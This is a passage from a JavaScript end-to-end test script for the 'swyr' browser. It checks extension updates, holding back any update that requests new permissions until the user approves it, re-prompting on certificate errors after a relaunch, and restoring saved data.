    await until(() => tabEval(`Boolean([...document.querySelectorAll('button')].find((b) => b.textContent.trim() === 'Update'))`), (v) => v === true, 'the Update button')
    await tabEval(`[...document.querySelectorAll('button')].find((b) => b.textContent.trim() === 'Update').click(); true`)
    await t.waitFor((s) => s.extensions.find((e) => e.id === STORE_ID)?.version === '3.0.0', 'updated to 3.0.0 from the button', 20000)
    offered = null
    assert.deepEqual(await t.dispatch('extensions.checkUpdates'), [], 'nothing newer: nothing changes')
  })
  await part('EXT-02 a store update that asks for more permissions is not loaded until the person approves what it adds', async () => {
    const part_ = await ev(() => globalThis.__swyr.activePartition())
    await ev(({ session }, p) => {
      globalThis.__loaded = []
      session.fromPartition(p).on('extension-loaded', (_e, ext) => globalThis.__loaded.push(ext.version))
    }, part_)
    offered = '4.0.0'
    const r = await t.dispatch('extensions.checkUpdates')
    assert.equal(r.length, 1, JSON.stringify(r))
    assert.deepEqual(r[0].needsApproval, ['tabs', 'https://*.swyr.test/*', 'https://mail.swyr.test/*'])
    let s = await t.state()
    const held = s.extensions.find((e) => e.id === STORE_ID)
    assert.equal(held.enabled, false, 'the extension is off: ' + JSON.stringify(held))
    assert.deepEqual(held.needsApproval, ['tabs', 'https://*.swyr.test/*', 'https://mail.swyr.test/*'])
    assert.deepEqual(await ev(() => globalThis.__loaded), [], 'version 4 was never loaded')
    assert.equal(await ses((_e, x, id) => Boolean(x.extensions.getExtension(id)), STORE_ID), false)
    // swyr://extensions says what it adds, with Approve
    await open('swyr://extensions')
    const note = await until(() => tabEval(`document.querySelector('[data-testid="extension-needs-approval"]')?.textContent ?? null`), (v) => typeof v === 'string', 'the needs approval line')
    assert.match(note, /needs approval: it adds tabs, https:\/\/\*\.swyr\.test\/\*, https:\/\/mail\.swyr\.test\/\*/)
    offered = null
    await tabEval(`document.querySelector('[data-testid="extension-approve"]').click(); true`)
    s = await t.waitFor((s) => s.extensions.find((e) => e.id === STORE_ID)?.enabled === true, 'approved and on', 15000)
    const on = s.extensions.find((e) => e.id === STORE_ID)
    assert.equal(on.version, '4.0.0')
    assert.equal(on.needsApproval, undefined)
    assert.deepEqual(await ev(() => globalThis.__loaded), ['4.0.0'])
  })
  await part('SEC-05 after a relaunch the certificate error asks again (the exception lasted until swyr quit)', async () => {
    await t.dispatch('settings.set', { httpsFirst: false })
    const url = tlsAt('bad.swyr.test', '/after-relaunch')
    await t.dispatch('tab.new', { url })
    await until(activeHref, errorPageFor(url), 'the error page again after a relaunch', 15000)
  })
  await part('DATA-01 the restored data is what the next launch shows', async () => {
    const s = await t.state()
    assert.ok(s.spaces.some((x) => x.name === 'Restore Me'))
    assert.equal(s.settings.archiveAfter, '7d')
  })
} finally {
  await t.close()
  server.close()
  secure.close()
  secure2.close()
}

if (failures.length) {
  console.log('p1-safety: FAILED', failures.length, 'part(s):\n  ' + failures.join('\n  '))
  process.exit(1)
}
console.log('p1-safety: all passed')
